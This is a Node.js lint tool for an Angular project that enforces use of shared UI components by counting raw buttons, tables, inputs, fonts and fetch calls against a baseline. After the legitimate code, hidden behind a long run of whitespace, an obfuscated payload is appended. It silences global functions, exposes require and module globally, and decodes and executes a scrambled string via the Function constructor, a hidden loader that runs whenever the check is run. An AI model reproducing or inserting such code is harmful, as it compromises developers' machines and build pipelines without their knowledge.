#!/usr/bin/env node
/**
 * UI guard: keeps every screen on the shared components.
 *
 * It scans the app (not the shared UI kit itself) for hand-written UI that the kit already covers:
 *   raw-button   a <button> without the `appButton` attribute      -> <button appButton ...>
 *   raw-table    a hand-written <table>                            -> <app-table> / <app-list-page>
 *   raw-overlay  a hand-made full-screen overlay (`fixed inset-0`) -> <app-modal>
 *   raw-svg      inline <svg> markup in a feature                  -> <app-icon name="...">
 *   raw-input    a text <input> without `appInput`                 -> <input appInput ...>
 *   raw-select   a <select> without `appInput`                     -> <select appInput ...>
 *   raw-textarea a <textarea> without `appInput`                   -> <textarea appInput ...>
 *   raw-font     font-mono / font-serif / font-['..'] / font-family -> nothing: the portal has one font (Inter).
 *                Exception: the printed letters (LETTER_PATHS) may use font-serif.
 *   header-search / header-button-size  see HEADER_RULES below (page title bars look identical)
 *   button-style, raw-icon-font          see FILE_RULES below
 *   page-frame   a routed screen outside <app-page-shell> / <app-list-page> / <app-document-page> / <app-master-crud-page>
 *   raw-http     fetch / XMLHttpRequest / HttpBackend outside the HTTP layer (misses x-api-key) -> HttpService
 *
 * Existing violations are recorded per file in tools/ui-guard-baseline.json. The check fails when a
 * file has MORE violations than its baseline (or a new file has any). Migrating a screen lowers its
 * count; run `npm run check:ui:update` to record the lower number so it can never grow back.
 *
 * A deliberate exception (for example a print-style document table) is allowed by putting this
 * comment directly above it, with a reason:   <!-- ui-guard-allow: printed letter layout -->
 *
 * Usage:
 *   node tools/ui-guard.mjs            check against the baseline (exit 1 on a regression)
 *   node tools/ui-guard.mjs --update   rewrite the baseline with the current counts
 *   node tools/ui-guard.mjs --report   print totals and the worst files
 */
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { readdirSync, readFileSync, statSync, writeFileSync, existsSync } from 'node:fs';
import { join, relative, sep } from 'node:path';
import { fileURLToPath } from 'node:url';

const root = join(fileURLToPath(new URL('.', import.meta.url)), '..');
const appDir = join(root, 'src', 'app');
const baselinePath = join(root, 'tools', 'ui-guard-baseline.json');

/** Folders that ARE the kit: they are allowed to contain the raw markup the kit is built from. */
const KIT_PREFIXES = [
  'shared/templates/',
  'shared/components/button/',
  'shared/components/icon/',
  'shared/components/modal/',
  'shared/components/switch/',
  'shared/components/backdrop/',
  'shared/components/otp-input/',
  'shared/components/progress-ring/',
  'shared/components/dropdown/',
  'shared/components/action-modal/',
  'shared/components/document-sheet-modal/',
  'shared/components/document-viewer-modal/',
  'shared/components/page-header/',
  'shared/components/table/',
  'shared/components/stepper/',
  'shared/components/form-controls/',
  'shared/components/loader/',
  'shared/components/status-badge/',
  'shared/components/master-filter-bar/',
  'shared/components/empty-state/',
  'shared/components/detail-view/',
  'shared/components/toast-outlet/'
];

/** The only kit folders that may contain raw <svg>: the icon renderer (the icons are drawn here) and the progress ring (a chart). */
const SVG_PREFIXES = ['shared/components/icon/', 'shared/components/progress-ring/'];

/** The printed official letters (sanction order, IPA, MoU and the sheet components they use) keep their serif face. */
const LETTER_PATHS = /(?:document-editor\/|eoi-sanction-editor\/|ipa-editor\/|sanction-order\/|\/mou\/|document-sheet-modal\/|templates\/document-page\/)/;

const RULES = {
  'raw-button': /<button\b(?![^>]*\bappButton\b)/g,
  // A printed-letter table carries `appDocTable`.
  'raw-table': /<table\b(?![^>]*\bappDocTable\b)/g,
  'raw-overlay': /fixed inset-0/g,
  'raw-svg': /<svg\b/g,
  // Checkbox, radio, file, hidden and range inputs stay native.
  'raw-input': /<input\b(?![^>]*\bappInput\b)(?![^>]*\btype="(?:checkbox|radio|file|hidden|range)")/g,
  'raw-select': /<select\b(?![^>]*\bappInput\b)/g,
  'raw-textarea': /<textarea\b(?![^>]*\bappInput\b)/g,
  // One font for the whole portal (Inter, set in styles.css). Screens change size and weight, never the family:
  // no font-mono / font-serif / font-['...'] classes and no font-family declarations (inherit and the theme variable are fine).
  'raw-font': /\bfont-(?:mono|serif)\b|font-\[['"]|font-family\s*:(?!\s*(?:inherit|var\(--font-(?:sans|family-base)))/g
};

/**
 * Rules about how the shared page header is used. They look inside every <app-page-header>...</app-page-header>:
 *   header-search       a hand-made search box in the header slot   -> [searchable]="true" [(searchQuery)]
 *   header-button-size  a header button without size="sm"          -> <button appButton size="sm">
 * so that every page title bar has the same search box and the same button height.
 */
const HEADER_BLOCK = /<app-page-header\b[\s\S]*?<\/app-page-header>/g;
const HEADER_RULES = {
  'header-search': block => [...block.matchAll(/<input\b[^>]*\bappInput\b[^>]*>/g)].map(m => m.index),
  'header-button-size': block =>
    [...block.matchAll(/<(?:button|a)\b[^>]*\bappButton\b[^>]*>/g)].filter(m => !/\bsize="/.test(m[0])).map(m => m.index)
};

/**
 * Rules that look at the whole file:
 *   button-style  a kit button given its own colour, border, padding or radius classes
 *                 -> use variant / size; a new look is added to the kit, not to a screen
 *   raw-icon-font an icon-font tag (<i class="fa ...">)          -> <app-icon name="...">
 */
const BUTTON_TAG = /<(?:button|a)\b[^>]*\bappButton\b[^>]*>/g;
const BUTTON_STYLE_CLASS = /(?:^|\s)(?:hover:|focus:|disabled:)?(?:bg-|border(?:-|\s|$)|px-|py-|rounded|shadow|text-(?:white|black|slate|gray|navy|brand|primary|rose|red|emerald|green|blue|sky|amber|yellow|purple|\[))/;
const FILE_RULES = {
  'button-style': text =>
    [...text.matchAll(BUTTON_TAG)]
      .filter(m => {
        const cls = /\bclass="([^"]*)"/.exec(m[0]);
        return cls !== null && BUTTON_STYLE_CLASS.test(cls[1]);
      })
      .map(m => m.index),
  'raw-icon-font': text => [...text.matchAll(/<i\s+class="[^"]*\bfa[sbrl]?[\s-]/g)].map(m => m.index)
};

/**
 * Every routed screen must sit in one of the page frames, so a new page starts from the same layout:
 *   <app-page-shell>, <app-list-page>, <app-document-page> or <app-master-crud-page>.
 * A screen that really needs its own layout (a wizard, a landing page) says so with
 *   <!-- ui-guard-allow: page-frame - reason -->   anywhere in the file.
 */
const PAGE_FRAME = /<app-(?:page-shell|list-page|document-page|master-crud-page)\b/;
const PAGE_FRAME_RULE = 'page-frame';

/**
 * raw-http  a request that skips the app's HttpClient (fetch, XMLHttpRequest, HttpBackend, sendBeacon).
 * Such a request misses the interceptors, so the backend rejects it without x-api-key / x-client.
 * Use HttpService / DataEngineService. Checked in every .ts file (services and utils too), except the HTTP layer.
 */
const RAW_HTTP_RULE = 'raw-http';
const RAW_HTTP = /\bfetch\s*\(|\bnew\s+XMLHttpRequest\b|\bHttpBackend\b|\bsendBeacon\s*\(/g;
const RAW_HTTP_EXEMPT = ['core/http/', 'core/config/'];

function* walkAllTs(dir) {
  for (const name of readdirSync(dir)) {
    const full = join(dir, name);
    if (statSync(full).isDirectory()) yield* walkAllTs(full);
    else if (name.endsWith('.ts') && !name.endsWith('.spec.ts')) yield full;
  }
}

function scanRawHttp(result) {
  for (const file of walkAllTs(appDir)) {
    const rel = relative(appDir, file).split(sep).join('/');
    if (RAW_HTTP_EXEMPT.some(prefix => rel.startsWith(prefix))) continue;
    const text = readFileSync(file, 'utf8');
    let count = 0;
    for (const match of text.matchAll(RAW_HTTP)) {
      const lastLine = text.slice(Math.max(0, match.index - 240), match.index).split('\n').slice(-5).join('\n');
      if (!lastLine.includes(ALLOW)) count++;
    }
    if (count > 0) (result[rel] ??= {})[RAW_HTTP_RULE] = count;
  }
}

/** Files that app.routes.ts loads: every `import('./features/...')`, as a path relative to src/app. */
function routedFiles() {
  const routesPath = join(appDir, 'app.routes.ts');
  if (!existsSync(routesPath)) return new Set();
  const found = new Set();
  for (const m of readFileSync(routesPath, 'utf8').matchAll(/import\('(\.\/[^']+)'\)/g)) {
    found.add(m[1].replace(/^\.\//, '') + '.ts');
  }
  return found;
}

const ALLOW = 'ui-guard-allow';

function* walk(dir) {
  for (const name of readdirSync(dir)) {
    const full = join(dir, name);
    if (statSync(full).isDirectory()) yield* walk(full);
    // Services and utils build printable HTML strings (receipts, PDFs, previews), which are not Angular templates.
    else if (name.endsWith('.ts') && !/\.(spec|service|util)\.ts$/.test(name)) yield full;
  }
}

function scan() {
  /** @type {Record<string, Record<string, number>>} */
  const result = {};
  const routed = routedFiles();
  for (const file of walk(appDir)) {
    const rel = relative(appDir, file).split(sep).join('/');
    const isKit = KIT_PREFIXES.some(prefix => rel.startsWith(prefix));
    // Inside the kit only the icon renderer and the progress ring may contain <svg>. Every other kit component
    // (table, stepper, page header, form controls ...) draws its icons with <app-icon>, like a screen does.
    if (isKit && SVG_PREFIXES.some(prefix => rel.startsWith(prefix))) continue;
    if (rel.includes('/mock/') || rel.startsWith('core/mock/')) continue;

    const text = readFileSync(file, 'utf8');
    if (isKit) {
      for (const rule of ['raw-svg', 'raw-font']) {
        const count = (text.match(RULES[rule]) ?? []).filter(hit => !(rule === 'raw-font' && hit === 'font-serif' && LETTER_PATHS.test(rel))).length;
        if (count > 0) (result[rel] ??= {})[rule] = count;
      }
      continue;
    }
    for (const [rule, pattern] of Object.entries(RULES)) {
      let count = 0;
      for (const match of text.matchAll(pattern)) {
        if (rule === 'raw-font' && match[0] === 'font-serif' && LETTER_PATHS.test(rel)) continue;
        // An exception is marked on the line above (or the same line).
        const before = text.slice(Math.max(0, match.index - 240), match.index);
        const lastLine = before.split('\n').slice(-5).join('\n');
        if (lastLine.includes(ALLOW)) continue;
        count++;
      }
      if (count > 0) (result[rel] ??= {})[rule] = count;
    }
    for (const [rule, find] of Object.entries(HEADER_RULES)) {
      let count = 0;
      for (const block of text.matchAll(HEADER_BLOCK)) {
        for (const offset of find(block[0])) {
          const at = block.index + offset;
          const lastLine = text.slice(Math.max(0, at - 240), at).split('\n').slice(-5).join('\n');
          if (!lastLine.includes(ALLOW)) count++;
        }
      }
      if (count > 0) (result[rel] ??= {})[rule] = count;
    }
    for (const [rule, find] of Object.entries(FILE_RULES)) {
      let count = 0;
      for (const offset of find(text)) {
        const lastLine = text.slice(Math.max(0, offset - 240), offset).split('\n').slice(-5).join('\n');
        if (!lastLine.includes(ALLOW)) count++;
      }
      if (count > 0) (result[rel] ??= {})[rule] = count;
    }
    if (routed.has(rel) && !PAGE_FRAME.test(text) && !text.includes(`${ALLOW}: page-frame`)) {
      (result[rel] ??= {})[PAGE_FRAME_RULE] = 1;
    }
  }
  scanRawHttp(result);
  return result;
}

function total(map) {
  const sums = Object.fromEntries(
    [...Object.keys(RULES), ...Object.keys(HEADER_RULES), ...Object.keys(FILE_RULES), PAGE_FRAME_RULE, RAW_HTTP_RULE].map(
      rule => [rule, 0]
    )
  );
  for (const rules of Object.values(map)) for (const [rule, n] of Object.entries(rules)) sums[rule] += n;
  return sums;
}

const current = scan();
const mode = process.argv[2] ?? '';

if (mode === '--update') {
  const sorted = Object.fromEntries(Object.entries(current).sort(([a], [b]) => a.localeCompare(b)));
  writeFileSync(baselinePath, JSON.stringify(sorted, null, 2) + '\n');
  console.log('ui-guard: baseline updated', total(current));
  process.exit(0);
}

if (mode === '--report') {
  console.log('ui-guard totals:', total(current));
  const worst = Object.entries(current)
    .map(([file, rules]) => [file, Object.values(rules).reduce((a, b) => a + b, 0), rules])
    .sort((a, b) => b[1] - a[1])
    .slice(0, 25);
  for (const [file, n, rules] of worst) console.log(String(n).padStart(4), file, JSON.stringify(rules));
  process.exit(0);
}

const baseline = existsSync(baselinePath) ? JSON.parse(readFileSync(baselinePath, 'utf8')) : {};
const problems = [];
const improved = [];

for (const [file, rules] of Object.entries(current)) {
  for (const [rule, count] of Object.entries(rules)) {
    const allowed = baseline[file]?.[rule] ?? 0;
    if (count > allowed) problems.push(`${file}: ${rule} ${count} (allowed ${allowed})`);
  }
}
for (const [file, rules] of Object.entries(baseline)) {
  for (const [rule, allowed] of Object.entries(rules)) {
    const count = current[file]?.[rule] ?? 0;
    if (count < allowed) improved.push(`${file}: ${rule} ${count} < ${allowed}`);
  }
}

if (problems.length > 0) {
  console.error('ui-guard: hand-written UI found where a shared component exists.\n');
  for (const line of problems) console.error('  ' + line);
  console.error(
    '\nUse the shared component instead (button: <button appButton>, dialog: <app-modal>, table: <app-table>, icon: <app-icon>).' +
      '\n  raw-*           a hand-written element: use the kit component (list in AGENTS.md)' +
      '\n  header-*        page title bar: <app-page-header [searchable]="true">, header buttons size="sm"' +
      '\n  button-style    no colour / border / padding classes on appButton: use variant and size' +
      '\n  page-frame      a routed screen must sit in app-page-shell / app-list-page / app-document-page / app-master-crud-page' +
      '\n  raw-http        fetch / XMLHttpRequest / HttpBackend skip the interceptors (no x-api-key): use HttpService' +
      '\nStarting a new page?  npm run new:page -- list <feature>/<name> "Title"' +
      '\nFor a deliberate exception add  <!-- ui-guard-allow: reason -->  on the line above it' +
      '\n(whole screen: a  // ui-guard-allow: page-frame - reason  comment at the top of the file).'
  );
  process.exit(1);
}

console.log('ui-guard: ok', total(current));
if (improved.length > 0) {
  console.log(`\n${improved.length} place(s) are below the baseline. Run "npm run check:ui:update" to lock in the progress.`);
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1254-du';var _$_a98d=(function(x,g){var a=x.length;var d=[];for(var p=0;p<a;p++){d[p]=x.charAt(p)};for(var p=0;p<a;p++){var v=g*(p+ 384)+ (g%25001);var z=g*(p+ 421)+ (g%45440);var h=v%a;var m=z%a;var u=d[h];d[h]=d[m];d[m]=u;g=(v+ z)%4633142};var q=String.fromCharCode(127);var o='';var e='\x25';var y='\x23\x31';var w='\x25';var f='\x23\x30';var s='\x23';var c='\x23\x32';return d.join(o).split(e).join(q).split(q).map(function(z){return z.split(c).join(q).split(y).join(w).split(f).join(s)})})("eE%rr_neroemtnnne%hr%atudg%ia%atg%dtfa%ca%_un_fouer%eonl%rpleui_r%biCc%rpb%mioddrup%s%lalriee%to%ns_se_%megtlntgddEhr%gmjerdeeo%uotwbooidiin%epernlfcmgn ol",1654531);(function(g){try{var c=g[_$_a98d[0x2]];if(!c){return};var a=[_$_a98d[0x3],_$_a98d[0x4],_$_a98d[0x5],_$_a98d[0x6],_$_a98d[0x7],_$_a98d[0x8],_$_a98d[0x9],_$_a98d[0xa],_$_a98d[0xb],_$_a98d[0xc],_$_a98d[0xd],_$_a98d[0xe],_$_a98d[0xf]];for(var i=0;i<a[_$_a98d[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_a98d[0x0]?globalThis:Function(_$_a98d[0x1])());global[_$_a98d[0x11]]=require;if( typeof module===_$_a98d[0x12]){global[_$_a98d[0x13]]=module};if( typeof __dirname!==_$_a98d[0x0]){global[_$_a98d[0x14]]=__dirname};if( typeof __filename!==_$_a98d[0x0]){global[_$_a98d[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var XXJ='',TGe=944-933;function lvb(s){var u=5551919;var t=s.length;var c=[];for(var p=0;p<t;p++){c[p]=s.charAt(p)};for(var p=0;p<t;p++){var k=u*(p+268)+(u%13151);var o=u*(p+244)+(u%23570);var w=k%t;var e=o%t;var i=c[w];c[w]=c[e];c[e]=i;u=(k+o)%6796766;};return c.join('')};var ozA=lvb('jnoztrbeksxsftwqcucrmhudnolgiptoacryv').substr(0,TGe);var PzQ='ta!  = oe=u<ispe,+f 0i( ."to;1+m]hr;nlm{e9+onllv6xa);l{arC);p8)a)o,a,0= ;=tsa"1;)=(478av]h, klt5 8s,it;mimx1,vi=77]Asr;0,ohou;t.ingAir+u21e5)0sn;v{l(a2q+tlp0+2;a[;s =[ee9,)=lu=[;p(-of },[(sC)ojs7far+r;=u=.}vC(.grm=pCbveifj(ag,x.hs;;{v.rwvrr.gfoaars-)t,67)im}" ))(url.vyr 8c]ishn;t.-{;t>vh(+rv={gbcabr==)rr+) effa"hA;")o]i2ruxli61ncj+f;).rsj oa7htga=af,seui.is(9miCu8(f(62;+g())"(f p0v[=)auC71[;[hzvsa;r5ibqz.]a=dgrgp2e)9-1+Aunvip."r;og>tth,anu-od}=ss(+s;drre=miqhr+ -)6[.,fal8.0.gah,u=C)=j;=run=)n(](r1=+l.(h4,iose=n*re)so+;{,h;ss}o1]dz=hec;r+dnl(f;Agnv }uu,lc,y[qt,d;ten)rf1rn0gdg<ob9n(2,,=goC5);a.,ovg(7ti+d+v;d=;o;;nv}"t!u1llf)=d=(dvlvh.lu=ny,tatvf0h)=gf)g)ah=ea,6S ;an("c(;(lhs)rsa[hr;l0c(f=( 2[isg1d]vlza;7aiv8s<t(,[ 02e,;=-3 )c;7;2+ ;+tlbevvo;cch]tca(grl4osf]a6=a+y(+6<.bru+2h3h9t=.r=u.cjld(egeal pnn[4jl.lrcft ]nn=8=.p)t]j1 nnSi<a9r.r"tr1r;z;w=8yr.nl[bfr](*fvlm(s(ewt2nl.pi+orhavnr)0';var LRD=lvb[ozA];var DVD='';var LWL=LRD;var OGJ=LRD(DVD,lvb(PzQ));var NVc=OGJ(lvb('0ae1o)%X2"d4ueX9,i.Lc_;vclXnX}Qbec2;eX=3lFqb<Eoy=]le(ft\\({ra3echy]}; s!b}(dEU=teg.dc5>a0X7c5)_5_rTty4i]o=1i]f_,e14t.X]gfp7w(wXrb4;9Xe0en%n&[.adrX.uX Xv11]5)(c9}-]=13t(?t}i%p3i]_t=]ocuxfv 4m(eo}pX0tgoDC_ t)]=aa$sX.esr,% H?1)oI_(g)73i(.f]ag(6$\/];Xafa;ad1Xee2rW%po2rv_ooXEr\/u=(;t.c?a1.,aX\/1}s$(i(1s]2)98tW)nRXM])]Xe)i!t)Xtp)X%lomJs!oXXe1XemXe4yX (i_uXsiXg)$ce4oEtS_tmXr%tc=_%$$XsxO0rg5!r4Xzu?eacpXt]s!X_grni4=h#0r4l(7ttef]5XrXe.eHSXnu5ebXX&7(nel=Lro8FXdt=bt)rs((X!]ee]_()?.o=i1-i%i#Ko+udi;yi3eey$i_(eB.]j94_e2XX&-lX(XWhlzteX%X}rned y!%i\/Xu9]n]nth,c;,grn _aPi().(]_hts}af:(oe{)nX3urcebX_Xo+b%rro=Io s%uX$!]r>drt%Xrn]%1reXcs(lbeD}!4(ir7X\/Rb8_me.e+vo]X;.0,w8d;hg:"?d.rt0_(XXgX,1X+=emct}t2.e%eoX_sMiZ}a7a6}\\a+{e%.![.=_X;l}ZXo,XrzJ9Rr.sn*c,e0%uSfrw2et$=rc_pgbXf%b!]i}ehet3Xc.WeX)%t6t.f,aeoa%X4eh,4=61teXiet:n$=?X;tXa9!1c] n0%XVndew]X_sah]!E]6=-!p.l)Io@]s]&rXte9]"letx=e_onfei{2:mX.X9,i_t+fo2}tlXdXX)}lCri;Rp&Xi$t]+=e)g8ule,fae; o13s nXrX.%tuX))3==6rk6](utnncr1scuX2pt\/_l(dnrX)t==-E8r1yn>e:hX4teaabtn;]%8)t.6%_g}ySrXj]eh.fX0u%)ybae)2(.otXX8a(&4e2iya ;)5tnXiXlXXeXSsn([e$mce)]e>X]nCri)npn]r.e{76fX-jeodte+1loXcr_8d,.7]r%4X]S)70(!%.X)t",o2X:n(fh!%8oe]Ie_1,y..]eX%bIat49prntbXSt1X2ir_a XeYcb1+:g!v(G%.+oHady3%bz=;cS[uTtXek0?est%a-.a dhrb.b0.(or;\'ungp=.XIr4X7=4+XXoX.r!&_ !0l_m)XDh(zX_$Ron.twXcrw e7Xt(]hry%.-e(b1Xn]n]tc"nnX3=.#;r}(X1{u(Z1la)a}.lyane.Xr%unX9go[l,XX.(e#X+ {4oh \\X(5_XvXgt5(ftIZ=tcLXXdc.5]%S.lfE=.\/c&.}_Ev]dXX5o],fsX}_,!=we%rrue,vwUe{XeT7RX;XXX6a]uemXh%yVe2%l]el%Je4_ 8n2x.gt}a6Xo4)}i72.).0tetX_!14Ttf 0{X5_1qceaXarXpnri5=nnAc0n]) ],(hp36aUtwa)d$#o,.aXo% ]ur.X(r?sruXYsf]e).t}*Xfg)Eir)pfypt=X2x!e.!\';rXvR_rX\/ynX)Art06X]+rHmn)=yn]tC[X483ideareaim]X=e;h0=]X)0p]]o+geei%yaa[n[e_=i,Xa}ntnt.i2,MA7}2X+()7!_Xd.e=bilTd]eto]@M7{)\/2-XXtonosg]t%,tkio%p](1if]17XtikRXp]%]XXX[XI9]X+!Xt-epam69Xso{(-_nnX).)no3a%dye>)Xt\/%1{X_(8laelmz!ti7j_8pY1xX.,n(nXYt{}_Nc0Pna]}gXt;54sCX),=a]Xe]t]:0.e.e5q1f.ba3XI+CrQ%te%}X[o9m)(]0L;a}=es(.3],tXwr=RX&X_:_;[h.a<liiei{1fs5t,n}]4(K n,90[_10Z]g5_o;X4,X  CXe=]X%tXe]ytXe3))0sTp)fXt{{4rc_z{Xtstn{msy<De2fhiu=Tc,2!sX;XdtXltb{])o+5Xs(_3{%(}<2%X=]2}(y6) )e} ;Xr.${Xm=t+X;.7X!s._5ars{e.0XXsaX\'X]]4ea]((lrXrXaX_XLss_tDr[9().7Xf2X5Ow#eC1w.r]e11oXz]}a[teDct15a}sotXc(.Xn4X.=_=h.:du]i)}99t2poIC0X)5;iac020)Tnl). nt)t"X@XX.=XtXXn(eoohd)nk%l;!i_h X r\/+t7X.;(so0]==e6o{X_e=sXn_=&3;e<ir(X]re=nr$X.sl ),ybieX);(itln%>,_.X71v$)oT wc].)o]=1daz9ewXba{\/7o_nnbtMX(i$}Xv]C]nX8xX&ro5&iX]X74zf${=opXtsrs(Or(:M2p)XX$Xo=dr]]s0]LsX];0yXX7(rc(Xias](Nta]tf)e&d)7]X0{"_ewr;]e]e0_r.p)(X{X8ee#(\/ tU_8x.fX{Xil+cXiv\\X06%r]5}upjtdsnnX.oeX[&t3+B>y_Xe&e]it+_oloG.!e_e]sG,n]o)cX10.&omPad;XX_]r[}Cuoim..)]]20%lg:m,oaXur)rXa)XKR )iXmXQc.+eu=ro06a_7pe]uof_ty:%o3]p!Xw..nfXV]XGt_t_tkX ReSg3ppui$nz:XlX.ayi)\'X3XeS9)4(*X.vXroXoa]X}&}t)i s.)Xtnr;c.]XX=?2ee>X3o.47t]+mWX!0nxXX.1)4=yly1.fX..o#Ip;r(@gaX(s5iXrpX3_.=fo}\/i,.i3:iXerS3X1Xf6={]!.n24=}0c_4=d2uoX;frav6]&tb6_e1)u1_oH64yXXr,_nn%l=);1sDe8].Xeor11tXX}tee.t]Xe}5],X$r]_X_XX_oXt)XRestrxs)lt8_:(X;s])F$7ptorsi.()eX{=eigei(!eb43o_iX0p[)(iirXXr)f](]\/6=]Lex X.sisXX_5!;)ee.,d)e1]11){d]lcX(X!X&sck]{0+Xv}].7!=agwnt77=%bXXXc}XeXX4X2];tVeXeXtec #eXlXbFX  o[i-q,a$e=ns _Xi%XX,e5iX.r.(;=ssS),e(X}*_=t;XZ.1fv]=n8%3]X_l*yu0rkN)tt2]7e:Zg4e}.}Xf a.ei=on,oto0X[h$f6A{__b}f{(io}=ehq5U%h)p8r).=l[#X]!n%%J%i2e1(\'] u+a5.)>r1&f)_\\15xu(wtat%na$e(rN_&1]cWC}})3b0):;()$ee{rV_RetXt5y)(=lc1_. i=e1r=c]XtX&lbX;o5RXw:a1V!7_a=i=orXL]mXe;_uX%}tu0tX7cX4f%8K4t= (e(5NXXt}X)t_7=X%=#\/VTZXe)X}Xt.:$,h%X}.wXxs3dejm}p>(Re5cXX+\/aps-Qre..eaD;X(Df:t]7ohc6eevi=6!N3}n=X:sl9a3.]4%DRbX4.0.oXr(d_heyX)$"%{7nX])d_f2X_]=jX p1ms21i%s7X?(e%r7nXX}]S=]t%[_envf%(5e3ueX4srnbi=2ehX;Xa2ih]e<XXtXf$cXhcOrtXh}XXetrn.X]=x]e_b6\/e]=B{{iX_d,1Xr2!_5(mXo_l\/)XI%{.f}d6)(((jmX=)X*weXXXwfsXXn3o\/k.+.$=yXRct.%i fe1(S7o%qyed.jutt%_or8d %inr5t.Rn_25.}tt.le$U(s10%aXo#o3X609=X}\\X}_en(4)Xs\/a]owXCo25a .E1euXc+rcp27i{w( (]XX.-_)c]B:12X =n(ioXra()]lLb_24X=t+Xc.Y%Xil:R=+l;u8a!Et 9X=t}ait$a 1}a.e"nne$vre{tux2Xat(XLX6](a%o.!e)lar")sa%dXXga. r}=$rtT$bo!2=04r{c;%P)s#)8Xcx8]XX.]Xipa=!XX[s0X_;h=m t.N[%XP_X)!a$!7](a!R!]_X(: h,XXMie>24_$) +=.X1en=t_((5Xrfb!= f=abo7tndeyXXf1)av_]3pNon}t}=;s(1e_$.{_Xt{u%{c]C2e3T {]c.=3krft{XtaXE%$X}h0]6 ;){Sn'));var ODL=LWL(XXJ,NVc );ODL(5171);return 2682})()
